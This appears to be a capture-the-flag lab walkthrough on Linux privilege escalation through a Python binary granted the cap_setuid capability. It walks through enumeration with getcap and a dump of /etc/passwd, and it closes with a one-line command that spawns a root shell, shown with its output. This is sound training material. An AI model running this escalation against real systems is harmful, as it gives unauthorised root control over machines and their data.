* **Difficulty**: Medium
* **Categories**: Capabilities
* **Description**:  The user can escalate privileges due to a binary with misconfigured capabilities.
* **Author**: malwaredetective

After logging into the box, you’ll find a Python script in your home directory:

```bash
hacker@root-crawler-level-7:~$ ls -l
total 4
-rwxr-xr-x 1 hacker hacker 1582 Jun 22 19:02 character_sheet.py
```

This script lets you view other users D&D character sheets.

```bash
hacker@root-crawler-level-7:~$ ./character_sheet.py
Welcome, Dungeon Master (DM)!
Select a character to review their character sheets.

Available options:
1. Read Tav's Character Sheet
2. Read Shadowheart's Character Sheet
3. Read Lae'zel's Character Sheet
4. Read Astarion's Character Sheet
5. Quit

Choose an option (1-5): 2
```

```bash
*** Accessing shadowheart's Character Sheet ***
Name:           Shadowheart
Race:           Half Elf
Class:          Cleric ; Domain: life
Background:

+ Stats
|str    12[1]
|dex    13[1]
|con    13[1]
|int    15[2]
|wis    16[3]
|chr    10[0]

+Skills  @ = prof; & = expert
   [1] Athletic (str)
   [1] Acrobatics (dex)
   [1] Sleight of Hand (dex)
   [1] Stealth (dex)
   [2] Arcana (int)
   [2] History (int)
   [2] Investigation (int)
   [2] Nature (int)
   [2] Religion (int)
   [3] Animal Handling (wis)
   [3] Insight (wis)
   [3] Medicine (wis)
   [3] Perception (wis)
   [3] Survival (wis)
   [0] Deception (chr)
   [0] Intimidation (chr)
   [0] Performance (chr)
   [0] Persuasion (chr)
```

Each user appears to have their own user account on the target and each user account appears to be permissioned correctly. 

```bash
hacker@root-crawler-level-7:~$ ls -la /home
total 36
drwxr-xr-x 1 root        root        4096 Jun 22 19:02 .
drwxr-xr-x 1 root        root        4096 Jun 22 19:02 ..
drwxr-x--- 1 astarion    astarion    4096 Jun 22 19:02 astarion
drwxr-x--- 1 hacker      hacker      4096 Jun 22 19:02 hacker
drwxr-x--- 1 laezel      laezel      4096 Jun 22 19:02 laezel
drwxr-x--- 1 shadowheart shadowheart 4096 Jun 22 19:02 shadowheart
drwxr-x--- 1 tav         tav         4096 Jun 22 19:02 tav
drwxr-x--- 2 ubuntu      ubuntu      4096 May 29 02:23 ubuntu
```

Reviewing the script, it appears to use the `os.setuid([ID])` function in order access the character sheets from other users home directories. We might be able to take advantage of this configuration to escalate our privileges. 

```python
#!/usr/bin/python3
import os
import sys

def read_character_sheet(uid, character_name):
    try:
        os.setuid(uid)
        print(f"\n*** Accessing {character_name}'s Character Sheet ***")
        os.system(f"cat /home/{character_name}/character_sheet.md")
    except PermissionError:
        print(f"Permission denied! Could not access {character_name}'s character sheet!")
    except Exception as e:
        print(f"An error occurred: {e}")

def main():
    print("Welcome, Dungeon Master (DM)!")
    print("Select a character to review their character sheets.\n")
    print("Available options:")
    print("1. Read Tav's Character Sheet")
    print("2. Read Shadowheart's Character Sheet")
    print("3. Read Lae'zel's Character Sheet")
    print("4. Read Astarion's Character Sheet")
    print("5. Quit\n")

    while True:
        try:
            choice = int(input("Choose an option (1-5): "))
            if choice == 1:
                read_character_sheet(1002, "tav")
            elif choice == 2:
                read_character_sheet(1003, "shadowheart")
            elif choice == 3:
                read_character_sheet(1004, "laezel")
            elif choice == 4:
                read_character_sheet(1005, "astarion")
            elif choice == 5:
                print("Exiting the DM's terminal. Happy adventuring!")
                sys.exit()
            else:
                print("Invalid choice. Please choose a valid option.")
        except ValueError:
            print("Please enter a number between 1 and 5.")

if __name__ == "__main__":
    main()
```

When enumerating with binaries with unusual capabilities, we identify the following entry: 

```bash
hacker@root-crawler-level-7:~$ getcap -r / 2> /dev/null
/usr/bin/python3.12 cap_setuid=ep
```

A note from GTFOBins: https://gtfobins.github.io/gtfobins/python/#capabilities adds some additional insights on how this can be exploited: "If the binary has the Linux `CAP_SETUID` capability set, it can be used as a backdoor to maintain privileged access by manipulating its own process UID."

Similar to the function we observed in `character_sheet.py`, we can use the `os.setuid([ID])` function to impersonate another user. 

Every user on a Linux system is assigned a unique User ID (UID). The root user always has UID `0`, while regular users typically start at `1000` and increment upwards. Knowing the UIDs will allow you to target specific users when using `os.setuid()` or similar functions. We can list all users and their UID's by reading `/etc/passwd` or check the UID of any specific user with the `id` command::

```bash
hacker@root-crawler-level-7:~$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:996:996:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:101::/nonexistent:/usr/sbin/nologin
systemd-resolve:x:995:995:systemd Resolver:/:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
hacker:x:1001:1001::/home/hacker:/bin/bash
tav:x:1002:1002::/home/tav:/bin/bash
shadowheart:x:1003:1003::/home/shadowheart:/bin/bash
laezel:x:1004:1004::/home/laezel:/bin/bash
astarion:x:1005:1005::/home/astarion:/bin/bash
```

```bash
hacker@root-crawler-level-7:~$ id shadowheart
uid=1003(shadowheart) gid=1003(shadowheart) groups=1003(shadowheart)
```

The following command will spawn a root shell: `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'`.

```
hacker@root-crawler-level-7:~$ python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
# id
uid=0(root) gid=1001(hacker) groups=1001(hacker)
```
